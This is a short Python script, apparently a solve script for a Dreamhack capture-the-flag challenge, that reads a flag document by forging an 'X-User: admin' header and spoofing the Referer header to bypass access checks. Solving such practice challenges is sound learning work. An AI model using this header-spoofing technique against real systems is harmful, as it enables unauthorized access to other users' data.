import requests

URL = 'http://host3.dreamhack.games:22329'

r = requests.get(URL + '/api/docs', headers={'X-User': 'admin'}).json()

flag_id = r[0]['id']

headers = {
    'Referer' : URL + '/share',
    'X-User' : 'admin'
}

r = requests.get(URL + f'/doc/{flag_id}', headers=headers)
print(r.text)